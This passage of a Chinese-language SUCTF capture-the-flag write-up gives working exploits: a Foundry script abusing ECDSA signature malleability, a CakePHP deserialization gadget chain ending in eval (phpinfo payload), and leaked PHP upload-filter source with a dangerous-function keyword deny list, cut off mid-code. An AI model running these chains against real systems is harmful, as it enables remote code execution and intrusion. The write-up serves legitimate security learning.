box" ); ( address signer , bytes32 signatureHash ) = _getSignerAndSignatureHash ( signature ); require ( signer == msg . sender , "Invalid signature" ); require ( signatureHash != alreadyUsedSignatureHash , "Signature already used" ); isOpened = true ; } } |

```
// SPDX-License-Identifier: UNLICENSED

pragma solidity
 
0
.
8
.
28
;

contract
 
MagicBox
 
{

 
struct
 
Signature
 
{

 
uint8
 
v
;

 
bytes32
 
r
;

 
bytes32
 
s
;

 
}

 
address
 
magician
;

 
bytes32
 
alreadyUsedSignatureHash
;

 
bool
 
isOpened
;

 
constructor
()
 
{}

 
function
 
isSolved
()
 
public
 
view
 
returns
 
(
bool
)
 
{

 
return
 
isOpened
;

 
}

 
function
 
getMessageHash
(
address
 
_magician
)
 
public
 
view
 
returns
 
(
bytes32
)
 
{

 
return
 
keccak256
(
abi
.
encodePacked
(
"I want to open the magic box"
,
 
_magician
,
 
address
(
this
),
 
block
.
chainid
));

 
}

 
function
 
_getSignerAndSignatureHash
(
Signature
 
memory
 
_signature
)
 
internal
 
view
 
returns
 
(
address
,
 
bytes32
)
 
{

 
address
 
signer
 
=
 
ecrecover
(
getMessageHash
(
msg
.
sender
),
 
_signature
.
v
,
 
_signature
.
r
,
 
_signature
.
s
);

 
bytes32
 
signatureHash
 
=
 
keccak256
(
abi
.
encodePacked
(
_signature
.
v
,
 
_signature
.
r
,
 
_signature
.
s
));

 
return
 
(
signer
,
 
signatureHash
);

 
}

 
function
 
signIn
(
Signature
 
memory
 
signature
)
 
external
 
{

 
require
(
magician
 
==
 
address
(
0
),
 
"Magician already signed in"
);

 
(
address
 
signer
,
 
bytes32
 
signatureHash
)
 
=
 
_getSignerAndSignatureHash
(
signature
);

 
require
(
signer
 
==
 
msg
.
sender
,
 
"Invalid signature"
);

 
magician
 
=
 
signer
;

 
alreadyUsedSignatureHash
 
=
 
signatureHash
;

 
}

 
function
 
openBox
(
Signature
 
memory
 
signature
)
 
external
 
{

 
require
(
magician
 
==
 
msg
.
sender
,
 
"Only magician can open the box"
);

 
(
address
 
signer
,
 
bytes32
 
signatureHash
)
 
=
 
_getSignerAndSignatureHash
(
signature
);

 
require
(
signer
 
==
 
msg
.
sender
,
 
"Invalid signature"
);

 
require
(
signatureHash
 
!=
 
alreadyUsedSignatureHash
,
 
"Signature already used"
);

 
isOpened
 
=
 
true
;

 
}

}
```

合约中的 signIn 和 openBox 方法都依赖于 ECDSA 签名，可以用 secp256k1 曲线签名调整了 s 值来绕过,步骤就是 获取原始签名->调整s值->使用重签后的签名来调用signIn 和 openBox 方法 ，直接 foundry 打

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30
```

| // SPDX-License-Identifier: MIT pragma solidity ^ 0 . 8 . 0 ; import { Script , console2 } from "forge-std/Script.sol" ; import { MagicBox } from "src/Chall.sol" ; contract exp is Script { function run () external { MagicBox target = MagicBox ( vm . envAddress ( "target" )); address attacker = vm . envAddress ( "account" ); uint256 privateKey = vm . envUint ( "key" ); bytes32 messageHash = target . getMessageHash ( attacker ); ( uint8 v1 , bytes32 r1 , bytes32 s1 ) = vm . sign ( privateKey , messageHash ); // secp256k1 曲线的阶 n uint256 n = uint256 ( 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141 ); v1 = 28 ; MagicBox . Signature memory signature1 = MagicBox . Signature ( v1 , r1 , s1 ); uint256 newS = n - uint256 ( s1 ); // 调整 s 的值，确保签名有效 MagicBox . Signature memory signature2 = MagicBox . Signature ( 27 , r1 , bytes32 ( newS )); vm . startBroadcast (); target . signIn ( signature1 ); target . openBox ( signature2 ); vm . stopBroadcast (); } } |

```
// SPDX-License-Identifier: MIT

pragma solidity
 
^
0
.
8
.
0
;

import
 
{
 
Script
,
 
console2
 
}
 
from
 
"forge-std/Script.sol"
;

import
 
{
 
MagicBox
 
}
 
from
 
"src/Chall.sol"
;

contract
 
exp
 
is
 
Script
 
{
 

 
function
 
run
()
 
external
 
{

 
MagicBox
 
target
 
=
 
MagicBox
(
vm
.
envAddress
(
"target"
));

 
address
 
attacker
 
=
 
vm
.
envAddress
(
"account"
);

 
uint256
 
privateKey
 
=
 
vm
.
envUint
(
"key"
);

 
bytes32
 
messageHash
 
=
 
target
.
getMessageHash
(
attacker
);

 
(
uint8
 
v1
,
 
bytes32
 
r1
,
 
bytes32
 
s1
)
 
=
 
vm
.
sign
(
privateKey
,
 
messageHash
);

 
// secp256k1 曲线的阶 n

 
uint256
 
n
 
=
 
uint256
(
0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
);

 
v1
 
=
 
28
;

 
MagicBox
.
Signature
 
memory
 
signature1
 
=
 
MagicBox
.
Signature
(
v1
,
 
r1
,
 
s1
);

 
uint256
 
newS
 
=
 
n
 
-
 
uint256
(
s1
);
 
// 调整 s 的值，确保签名有效

 
MagicBox
.
Signature
 
memory
 
signature2
 
=
 
MagicBox
.
Signature
(
27
,
 
r1
,
 
bytes32
(
newS
));

 
vm
.
startBroadcast
();

 
target
.
signIn
(
signature1
);

 
target
.
openBox
(
signature2
);

 
vm
.
stopBroadcast
();

 
}

}
```

🥰🥰🥰 SUCTF{C0n9r4ts!Y0u’re_An_0ut5taNd1ng_OnchA1n_Ma9ic1an.}

## WEB

### SU_POP

看了一下是 Cakephp5.1.4 版本,那大抵是得自己找反序列化的链子了,链子的顺序如下

| 1 2 3 4 5 |

```
1

2

3

4

5
```

| React\Promise\Internal\RejectedPromise :: __destruct () --> Cake\Http\Response :: __toString () --> Cake\ORM\Table :: __call () --> Cake\ORM\BehaviorRegistry :: call () --> PHPUnit\Framework\MockObject\Generator\MockClass :: generate () |

```
React\Promise\Internal\RejectedPromise
::
__destruct
()

-->
Cake\Http\Response
::
__toString
()

-->
Cake\ORM\Table
::
__call
()

-->
Cake\ORM\BehaviorRegistry
::
call
()

-->
PHPUnit\Framework\MockObject\Generator\MockClass
::
generate
()
```

既然是反序列化调用链,那就先找 source 点,反序列化起点⽆⾮是 __destruct 或 __wakeup ⽅法， __wakeup ⼀般⽤于作对象初始化,故多选择 __destruct ⽅法作为起点,全文搜索一下都查看后发现就这个 source 点比较合适

大多框架的反序列化 sink 点会选择 __call ⽅法,⼀般可能的危险操作都在 __call ⽅法上,当然也要找变量可控较多且可利⽤的方法( method ⼤多不可控了)
这里的 __call 进一步到 call 方法可以参考这个文章

https://xz.aliyun.com/t/9995?time__1311=n4%2BxnD0DuDRDcGiGCDyDBqOoWP0K5PDt1QYQhOe4D#toc-7

控制 _methodMap 将 rewind 映射到 MockClass 最后利用 generate 写

最后 exp 如下(还要一个 find 提权)

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62

63

64

65

66

67

68

69

70

71

72

73

74

75

76

77

78

79

80

81

82

83

84

85

86

87

88

89

90

91

92

93

94

95

96

97
```

| reason = new \Cake\Http\Response (); } public function __destruct () { if ( $this -> handled ) { return ; } $handler = null ; if ( $handler === null ) { $message = 'Unhandled promise rejection with ' . $this -> reason ; \error_log ( message : $message ); return ; } } } namespace Cake\Http ; class Response { public $stream ; public function __construct () { $this -> stream = new \Cake\ORM\Table (); } public function __toString () { $this -> stream -> rewind (); return $this -> stream -> getContents (); } } namespace Cake\ORM ; class Table { public $_behaviors ; public function __construct () { $this -> _behaviors = new BehaviorRegistry (); } public function __call ( string $method , array $args ) { if ( $this -> _behaviors -> hasMethod ( $method )) { return $this -> _behaviors -> call ( $method , $args ); } } } class ObjectRegistry {} class BehaviorRegistry extends ObjectRegistry { public $_methodMap ; public $_loaded ; public function __construct () { $this -> _methodMap = [ 'rewind' => [ 'test' , 'generate' ]]; $this -> _loaded = [ 'test' => new \PHPUnit\Framework\MockObject\Generator\MockClass ()]; } public function hasMethod ( string $method ) : bool { $method = strtolower ( $method ); return isset ( $this -> _methodMap [ $method ]); } public function has ( string $name ) : bool { return isset ( $this -> _loaded [ $name ]); } public function call ( string $method , array $args = []) { $method = strtolower ( $method ); if ( $this -> hasMethod ( $method ) && $this -> has ( $this -> _methodMap [ $method ][ 0 ])) { list ( $behavior , $callMethod ) = $this -> _methodMap [ $method ]; return $this -> _loaded [ $behavior ] -> { $callMethod }( ... $args ); } } } namespace PHPUnit\Framework\MockObject\Generator ; final class MockClass { public $classCode ; public $mockName ; public function __construct () { $this -> classCode = ' $command = "phpinfo();" ; $this -> mockName = "y7" ; } public function generate () { if ( ! class_exists ( $this -> mockName , false )) { eval ( $this -> classCode ); } return $this -> mockName ; } } namespace React\Promise\Internal ; $shizi = new RejectedPromise (); echo base64_encode ( serialize ( $shizi )); ?> |

```
reason
 
=
 
new
 
\Cake\Http\Response
();

 
}

 
public
 
function
 
__destruct
()
 
{

 
if
 
(
$this
->
handled
)
 
{

 
return
;
 

 
}

 
$handler
 
=
 
null
;
 

 
if
 
(
$handler
 
===
 
null
)
 
{

 
$message
 
=
 
'Unhandled promise rejection with '
 
.
 
$this
->
reason
;

 
\error_log
(
message
:
 
$message
);
 

 
return
;

 
}

 
}

}

namespace
 
Cake\Http
;

class
 
Response
 
{

 
public
 
$stream
;

 
public
 
function
 
__construct
()
 
{

 
$this
->
stream
 
=
 
new
 
\Cake\ORM\Table
();

 
}

 
public
 
function
 
__toString
()
 
{

 
$this
->
stream
->
rewind
();
 

 
return
 
$this
->
stream
->
getContents
();
 

 
}

}

namespace
 
Cake\ORM
;

class
 
Table
 
{

 
public
 
$_behaviors
;

 
public
 
function
 
__construct
()
 
{

 
$this
->
_behaviors
 
=
 
new
 
BehaviorRegistry
();

 
}

 
public
 
function
 
__call
(
string
 
$method
,
 
array
 
$args
)
 
{

 
if
 
(
$this
->
_behaviors
->
hasMethod
(
$method
))
 
{

 
return
 
$this
->
_behaviors
->
call
(
$method
,
 
$args
);

 
}

 
}

}

class
 
ObjectRegistry
 
{}

class
 
BehaviorRegistry
 
extends
 
ObjectRegistry
 
{

 
public
 
$_methodMap
;

 
public
 
$_loaded
;

 
public
 
function
 
__construct
()
 
{

 
$this
->
_methodMap
 
=
 
[
'rewind'
 
=>
 
[
'test'
,
 
'generate'
]];

 
$this
->
_loaded
 
=
 
[
'test'
 
=>
 
new
 
\PHPUnit\Framework\MockObject\Generator\MockClass
()];

 
}

 
public
 
function
 
hasMethod
(
string
 
$method
)
:
 
bool
 
{

 
$method
 
=
 
strtolower
(
$method
);

 
return
 
isset
(
$this
->
_methodMap
[
$method
]);

 
}

 
public
 
function
 
has
(
string
 
$name
)
:
 
bool
 
{

 
return
 
isset
(
$this
->
_loaded
[
$name
]);

 
}

 
public
 
function
 
call
(
string
 
$method
,
 
array
 
$args
 
=
 
[])
 
{

 
$method
 
=
 
strtolower
(
$method
);
 

 
if
 
(
$this
->
hasMethod
(
$method
)
 
&&
 
$this
->
has
(
$this
->
_methodMap
[
$method
][
0
]))
 
{

 
list
(
$behavior
,
 
$callMethod
)
 
=
 
$this
->
_methodMap
[
$method
];

 
return
 
$this
->
_loaded
[
$behavior
]
->
{
$callMethod
}(
...
$args
);

 
}

 
}

}

namespace
 
PHPUnit\Framework\MockObject\Generator
;

final
 
class
 
MockClass
 
{

 
public
 
$classCode
;

 
public
 
$mockName
;

 
public
 
function
 
__construct
()
 
{

 
$this
->
classCode
 
=
 
'

 
$command
 
=
 
"phpinfo();"
;

 
$this
->
mockName
 
=
 
"y7"
;

 
}

 
public
 
function
 
generate
()
 
{

 
if
 
(
!
class_exists
(
$this
->
mockName
,
 
false
))
 
{

 
eval
(
$this
->
classCode
);

 
}

 
return
 
$this
->
mockName
;
 

 
}

}

namespace
 
React\Promise\Internal
;

$shizi
 
=
 
new
 
RejectedPromise
();

echo
 
base64_encode
(
serialize
(
$shizi
));

?>
```

### SU_photogallery

首先先看一下前端的表单,然后看页面测试了一下就可以直接上传 ZIP 文件

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62

63

64

65

66

67

68

69

70

71

72

73

74

75

76

77

78

79

80

81

82

83

84

85

86

87

88

89

90

91

92

93

94

95
```

| <!DOCTYPE html> < html lang = "en" > < head > < meta charset = "UTF-8" > < meta http-equiv = "X-UA-Compatible" content = "IE=edge" > < meta name = "viewport" content = "width=device-width, initial-scale=1.0" > < title > SU photogallery </ title > < link rel = "stylesheet" href = "./index.css" > < link rel = "icon" href = "SU.ico" type = "image/x-icon" > </ head > < body > < div class = "container" > <!-- 上传单个图片 --> < div class = "container_form container-image" > < form action = "" method = "post" class = "form" id = "form2" > < h1 class = "form_title" > Working... </ h1 > </ form > </ div > <!-- 上传压缩包 --> < div class = "container_form container-zip" > < form action = "unzip.php" method = "POST" enctype = "multipart/form-data" class = "form" id = "form2" > < h1 class = "form_title" > Upload zip </ h1 > < input type = "file" name = "file" id = "file" accept = ".zip" required class = "upload_zip" > < br >< br > < button type = "submit" class = "btn" > Upload </ button > </ form > </ div > <!-- 罩 --> < div class = "container_mask" > < div class = "mask" > < div class = "mask_cover mask-left" > < button type = "button" class = "btn" id = "image" > 上传图片 </ button > </ div > < div class = "mask_cover mask-right" > < button type = "button" class = "btn" id = "zip" > 批量上传 </ button > </ div > </ div > </ div > </ div > < script > function getQueryParam ( param ) { const urlParams = new URLSearchParams ( window . location . search ); return urlParams . get ( param ); } const status = getQueryParam ( 'status' ); if ( status ) { switch ( status ) { case 'success' : alert ( '文件上传成功！' ); break ; case 'zip_not_found' : alert ( '上传的文件不存在，请检查后重试！' ); break ; case 'zip_open_failed' : alert ( '无法打开 ZIP 文件，请检查文件格式！' ); break ; case 'malicious_content_detected' : alert ( '答应我，别这样！' ); break ; case 'mkdir_failed' : alert ( '创建解压目录失败，请联系管理员！' ); break ; case 'extract_failed' : alert ( '解压文件失败，别搞！' ); break ; case 'move_failed' : alert ( '移动文件失败，请检查文件路径！' ); break ; case 'file_error' : alert ( '文件上传失败，请重新尝试！' ); break ; default : alert ( '未知错误，请稍后重试！' ); } } const loginBtn = document . getElementById ( "image" ); const enrollBtn = document . getElementById ( "zip" ); const fistForm = document . getElementById ( "form1" ); const secondForm = document . getElementById ( "form2" ); const container = document . querySelector ( ".container" ); enrollBtn . addEventListener ( "click" , () => { container . classList . add ( "right-cover-active" ); }); loginBtn . addEventListener ( "click" , () => { container . classList . remove ( "right-cover-active" ); }); </ script > </ body > </ html > |

```
<!DOCTYPE html>

<
html
 
lang
=
"en"
>

<
head
>

 
<
meta
 
charset
=
"UTF-8"
>

 
<
meta
 
http-equiv
=
"X-UA-Compatible"
 
content
=
"IE=edge"
>

 
<
meta
 
name
=
"viewport"
 
content
=
"width=device-width, initial-scale=1.0"
>

 
<
title
>
SU photogallery
</
title
>

 
<
link
 
rel
=
"stylesheet"
 
href
=
"./index.css"
>

 
<
link
 
rel
=
"icon"
 
href
=
"SU.ico"
 
type
=
"image/x-icon"
>

</
head
>

<
body
>

 
<
div
 
class
=
"container"
>

 
<!-- 上传单个图片 -->

 
<
div
 
class
=
"container_form container-image"
>

 
<
form
 
action
=
""
 
method
=
"post"
 
class
=
"form"
 
id
=
"form2"
>

 
<
h1
 
class
=
"form_title"
>
Working...
</
h1
>

 
</
form
>

 
</
div
>

 
<!-- 上传压缩包 -->

 
<
div
 
class
=
"container_form container-zip"
>

 
<
form
 
action
=
"unzip.php"
 
method
=
"POST"
 
enctype
=
"multipart/form-data"
 
class
=
"form"
 
id
=
"form2"
>

 
<
h1
 
class
=
"form_title"
>
Upload zip
</
h1
>

 
<
input
 
type
=
"file"
 
name
=
"file"
 
id
=
"file"
 
accept
=
".zip"
 
required
 
class
=
"upload_zip"
>

 
<
br
><
br
>

 
<
button
 
type
=
"submit"
 
class
=
"btn"
>
Upload
</
button
>

 
</
form
>

 
</
div
>
 

 
<!-- 罩 -->

 
<
div
 
class
=
"container_mask"
>

 
<
div
 
class
=
"mask"
>

 
<
div
 
class
=
"mask_cover mask-left"
>

 
<
button
 
type
=
"button"
 
class
=
"btn"
 
id
=
"image"
>
上传图片
</
button
>

 
</
div
>

 
<
div
 
class
=
"mask_cover mask-right"
>

 
<
button
 
type
=
"button"
 
class
=
"btn"
 
id
=
"zip"
>
批量上传
</
button
>

 
</
div
>

 
</
div
>

 
</
div
>

 
</
div
>

 
<
script
>

 
function
 
getQueryParam
(
param
)
 
{

 
const
 
urlParams
 
=
 
new
 
URLSearchParams
(
window
.
location
.
search
);

 
return
 
urlParams
.
get
(
param
);

 
}

 
const
 
status
 
=
 
getQueryParam
(
'status'
);

 
if
 
(
status
)
 
{

 
switch
 
(
status
)
 
{

 
case
 
'success'
:

 
alert
(
'文件上传成功！'
);

 
break
;

 
case
 
'zip_not_found'
:

 
alert
(
'上传的文件不存在，请检查后重试！'
);

 
break
;

 
case
 
'zip_open_failed'
:

 
alert
(
'无法打开 ZIP 文件，请检查文件格式！'
);

 
break
;

 
case
 
'malicious_content_detected'
:

 
alert
(
'答应我，别这样！'
);

 
break
;

 
case
 
'mkdir_failed'
:

 
alert
(
'创建解压目录失败，请联系管理员！'
);

 
break
;

 
case
 
'extract_failed'
:

 
alert
(
'解压文件失败，别搞！'
);

 
break
;

 
case
 
'move_failed'
:

 
alert
(
'移动文件失败，请检查文件路径！'
);

 
break
;

 
case
 
'file_error'
:

 
alert
(
'文件上传失败，请重新尝试！'
);

 
break
;

 
default
:

 
alert
(
'未知错误，请稍后重试！'
);

 
}

 
}

 
const
 
loginBtn
 
=
 
document
.
getElementById
(
"image"
);

 
const
 
enrollBtn
 
=
 
document
.
getElementById
(
"zip"
);

 
const
 
fistForm
 
=
 
document
.
getElementById
(
"form1"
);

 
const
 
secondForm
 
=
 
document
.
getElementById
(
"form2"
);

 
const
 
container
 
=
 
document
.
querySelector
(
".container"
);

 
enrollBtn
.
addEventListener
(
"click"
,
 
()
 
=>
 
{

 
container
.
classList
.
add
(
"right-cover-active"
);

 
});

 
loginBtn
.
addEventListener
(
"click"
,
 
()
 
=>
 
{

 
container
.
classList
.
remove
(
"right-cover-active"
);

 
});

 
</
script
>

</
body
>

</
html
>
```

简单的扫了个目录发现了 robots.txt 读取后查看说看 node.md

不过也就是再次提醒了可以去使用一下 ZIP ，这里随便上传一些有恶意图片的压缩包会被 WAF ，于是这里就是想着继续去尝试寻找信息,然后因为之前 XCTF Final 遇到的一题 PHP 的于是现在就会下意识的测试一下是否存在 PHP Development Server src disclosure 漏洞没想到真有

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 98 99 100 101 102 103 104 105 106 107 108 109 110 111 112 113 114 115 116 117 118 119 120 121 122 123 124 125 126 127 128 129 130 131 132 133 134 135 136 137 138 139 140 141 142 143 144 145 146 147 148 149 150 151 152 153 154 155 156 157 158 159 160 161 162 163 164 165 166 167 168 169 170 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

 10

 11

 12

 13

 14

 15

 16

 17

 18

 19

 20

 21

 22

 23

 24

 25

 26

 27

 28

 29

 30

 31

 32

 33

 34

 35

 36

 37

 38

 39

 40

 41

 42

 43

 44

 45

 46

 47

 48

 49

 50

 51

 52

 53

 54

 55

 56

 57

 58

 59

 60

 61

 62

 63

 64

 65

 66

 67

 68

 69

 70

 71

 72

 73

 74

 75

 76

 77

 78

 79

 80

 81

 82

 83

 84

 85

 86

 87

 88

 89

 90

 91

 92

 93

 94

 95

 96

 97

 98

 99

100

101

102

103

104

105

106

107

108

109

110

111

112

113

114

115

116

117

118

119

120

121

122

123

124

125

126

127

128

129

130

131

132

133

134

135

136

137

138

139

140

141

142

143

144

145

146

147

148

149

150

151

152

153

154

155

156

157

158

159

160

161

162

163

164

165

166

167

168

169

170
```

| <? php error_reporting ( 0 ); function get_extension ( $filename ){ return pathinfo ( $filename , PATHINFO_EXTENSION ); } function check_extension ( $filename , $path ){ $filePath = $path . DIRECTORY_SEPARATOR . $filename ; if ( is_file ( $filePath )) { $extension = strtolower ( get_extension ( $filename )); if ( ! in_array ( $extension , [ 'jpg' , 'jpeg' , 'png' , 'gif' ])) { if ( ! unlink ( $filePath )) { // echo "Fail to delete file: $filename\n"; return false ; } else { // echo "This file format is not supported:$extension\n"; return false ; } } else { return true ; } } else { // echo "nofile"; return false ; } } function file_rename ( $path , $file ){ $randomName = md5 ( uniqid () . rand ( 0 , 99999 )) . '.' . get_extension ( $file ); $oldPath = $path . DIRECTORY_SEPARATOR . $file ; $newPath = $path . DIRECTORY_SEPARATOR . $randomName ; if ( ! rename ( $oldPath , $newPath )) { unlink ( $path . DIRECTORY_SEPARATOR . $file ); // echo "Fail to rename file: $file\n"; return false ; } else { return true ; } } function move_file ( $path , $basePath ){ foreach ( glob ( $path . DIRECTORY_SEPARATOR . '*' ) as $file ) { $destination = $basePath . DIRECTORY_SEPARATOR . basename ( $file ); if ( ! rename ( $file , $destination )){ // echo "Fail to rename file: $file\n"; return false ; } } return true ; } function check_base ( $fileContent ){ $keywords = [ 'eval' , 'base64' , 'shell_exec' , 'system' , 'passthru' , 'assert' , 'flag' , 'exec' , 'phar' , 'xml' , 'DOCTYPE' , 'iconv' , 'zip' , 'file' , 'chr' , 'hex2bin' , 'dir' , 'function' , 'pcntl_exec' , 'array' , 'include' , 'require' , 'call_user_func' , 'getallheaders' , 'get_defined_vars' , 'info' ]; $base64_keywords = []; foreach ( $keywords as $keyword ) { $base64_keywords [] = base64_encode ( $keyword ); } foreach ( $base64_keywords as $base64_keyword ) { if ( strpos ( $fileContent , $base64_keyword ) !== false ) { return true ; } else { return false ; } } } function check_content ( $zip ){ for ( $i = 0 ; $i < $zip -> numFiles ; $i ++ ) { $fileInfo = $zip -> statIndex ( $i ); $fileName = $fileInfo [ 'name' ]; if ( preg_match ( '/\.\.(\/|\.|%2e%2e%2f)/i' , $fileName )) { return false ; } // echo "Checking file: $fileName\n"; $fileContent = $zip -> getFromName ( $fileName ); if ( preg_match ( '/(eval|base64|shell_exec|system|passthru|assert|flag|exec|phar|xml|DOCTYPE|iconv|zip|file|chr|hex2bin|dir|function|pcntl_exec|array|include|require|call_user_func|getallheaders|get_defined_vars|info)/i' , $fileContent ) || check_base ( $fileContent )) { // echo "Don't hack me!\n"; return false ; } else { continue ; } } return true ; } function unzip ( $zipname , $basePath ) { $zip = new ZipArchive ; if ( ! file_exists ( $zipname )) { // echo "Zip file does not exist"; return "zip_not_found" ; } if ( ! $zip -> open ( $zipname )) { // echo "Fail to open zip file"; return "zip_open_failed" ; } if ( ! check_content ( $zip )) { return "malicious_content_detected" ; } $randomDir = 'tmp_' . md5 ( uniqid () . rand ( 0 , 99999 )); $path = $basePath . DIRECTORY_SEPARATOR . $randomDir ; if ( ! mkdir ( $path , 0777 , true )) { // echo "Fail to create directory"; $zip -> close (); return "mkdir_failed" ; } if ( ! $zip -> extractTo ( $path )) { // echo "Fail to extract zip file"; $zip -> close (); } for ( $i = 0 ; $i < $zip -> numFiles ; $i ++ ) { $fileInfo = $zip -> statIndex ( $i ); $fileName = $fileInfo [ 'name' ]; if ( ! check_extension ( $fileName , $path )) { // echo "Unsupported file extension"; continue ; } if ( ! file_rename ( $path , $fileName )) { // echo "File rename failed"; continue ; } } if ( ! move_file ( $path , $basePath )) { $zip -> close (); // echo "Fail to move file"; return "move_failed" ; } rmdir ( $path ); $zip -> close (); return true ; } $uploadDir = __DIR__ . DIRECTORY_SEPARATOR . 'upload/suimages/' ; if ( ! is_dir ( $uploadDir )) { mkdir ( $uploadDir , 0777 , true ); } if ( isset ( $_FILES [ 'file' ]) && $_FILES [ 'file' ][ 'error' ] === UPLOAD_ERR_OK ) { $uploadedFile = $_FILES [ 'file' ]; $zipname = $uploadedFile [ 'tmp_name' ]; $path = $uploadDir ; $result = unzip ( $zipname , $path ); if ( $result === true ) { header ( "Location: index.html?status=success" ); exit (); } else { header ( "Location: index.html?status= $result " ); exit (); } } else { header ( "Location: index.html?status=file_error" ); exit (); } |

```
<?
php

error_reporting
(
0
);

function
 
get_extension
(
$filename
){

 
return
 
pathinfo
(
$filename
,
 
PATHINFO_EXTENSION
);

}

function
 
check_extension
(
$filename
,
$path
){

 
$filePath
 
=
 
$path
 
.
 
DIRECTORY_SEPARATOR
 
.
 
$filename
;

 

 
if
 
(
is_file
(
$filePath
))
 
{

 
$extension
 
=
 
strtolower
(
get_extension
(
$filename
));

 
if
 
(
!
in_array
(
$extension
,
 
[
'jpg'
,
 
'jpeg'
,
 
'png'
,
 
'gif'
]))
 
{

 
if
 
(
!
unlink
(
$filePath
))
 
{

 
// echo "Fail to delete file: $filename\n";

 
return
 
false
;

 
}

 
else
{

 
// echo "This file format is not supported:$extension\n";

 
return
 
false
;

 
}

 

 
}

 
else
{

 
return
 
true
;

 
}

}

else
{

 
// echo "nofile";

 
return
 
false
;

}

}

function
 
file_rename
 
(
$path
,
$file
){

 
$randomName
 
=
 
md5
(
uniqid
()
.
rand
(
0
,
 
99999
))
 
.
 
'.'
 
.
 
get_extension
(
$file
);

 
$oldPath
 
=
 
$path
 
.
 
DIRECTORY_SEPARATOR
 
.
 
$file
;

 
$newPath
 
=
 
$path
 
.
 
DIRECTORY_SEPARATOR
 
.
 
$randomName
;

 
if
 
(
!
rename
(
$oldPath
,
 
$newPath
))
 
{

 
unlink
(
$path
 
.
 
DIRECTORY_SEPARATOR
 
.
 
$file
);

 
// echo "Fail to rename file: $file\n";

 
return
 
false
;

 
}

 
else
{

 
return
 
true
;

 
}

}

function
 
move_file
(
$path
,
$basePath
){

 
foreach
 
(
glob
(
$path
 
.
 
DIRECTORY_SEPARATOR
 
.
 
'*'
)
 
as
 
$file
)
 
{

 
$destination
 
=
 
$basePath
 
.
 
DIRECTORY_SEPARATOR
 
.
 
basename
(
$file
);

 
if
 
(
!
rename
(
$file
,
 
$destination
)){

 
// echo "Fail to rename file: $file\n";

 
return
 
false
;

 
}

 

 
}

 
return
 
true
;

}

function
 
check_base
(
$fileContent
){

 
$keywords
 
=
 
[
'eval'
,
 
'base64'
,
 
'shell_exec'
,
 
'system'
,
 
'passthru'
,
 
'assert'
,
 
'flag'
,
 
'exec'
,
 
'phar'
,
 
'xml'
,
 
'DOCTYPE'
,
 
'iconv'
,
 
'zip'
,
 
'file'
,
 
'chr'
,
 
'hex2bin'
,
 
'dir'
,
 
'function'
,
 
'pcntl_exec'
,
 
'array'
,
 
'include'
,
 
'require'
,
 
'call_user_func'
,
 
'getallheaders'
,
 
'get_defined_vars'
,
'info'
];

 
$base64_keywords
 
=
 
[];

 
foreach
 
(
$keywords
 
as
 
$keyword
)
 
{

 
$base64_keywords
[]
 
=
 
base64_encode
(
$keyword
);

 
}

 
foreach
 
(
$base64_keywords
 
as
 
$base64_keyword
)
 
{

 
if
 
(
strpos
(
$fileContent
,
 
$base64_keyword
)
!==
 
false
)
 
{

 
return
 
true
;

 
}

 
else
{

 
return
 
false
;

 
}

 
}

}

function
 
check_content
(
$zip
){

 
for
 
(
$i
 
=
 
0
;
 
$i
 
<
 
$zip
->
numFiles
;
 
$i
++
)
 
{

 
$fileInfo
 
=
 
$zip
->
statIndex
(
$i
);

 
$fileName
 
=
 
$fileInfo
[
'name'
];

 
if
 
(
preg_match
(
'/\.\.(\/|\.|%2e%2e%2f)/i'
,
 
$fileName
))
 
{

 
return
 
false
;
 

 
}

 
// echo "Checking file: $fileName\n";

 
$fileContent
 
=
 
$zip
->
getFromName
(
$fileName
);

 

 
if
 
(
preg_match
(
'/(eval|base64|shell_exec|system|passthru|assert|flag|exec|phar|xml|DOCTYPE|iconv|zip|file|chr|hex2bin|dir|function|pcntl_exec|array|include|require|call_user_func|getallheaders|get_defined_vars|info)/i'
,
 
$fileContent
)
 
||
 
check_base
(
$fileContent
))
 
{

 
// echo "Don't hack me!\n"; 

 
return
 
false
;

 
}

 
else
 
{

 
continue
;

 
}

 
}

 
return
 
true
;

}

function
 
unzip
(
$zipname
,
 
$basePath
)
 
{

 
$zip
 
=
 
new
 
ZipArchive
;

 
if
 
(
!
file_exists
(
$zipname
))
 
{

 
// echo "Zip file does not exist";

 
return
 
"zip_not_found"
;

 
}

 
if
 
(
!
$zip
->
open
(
$zipname
))
 
{

 
// echo "Fail to open zip file";

 
return
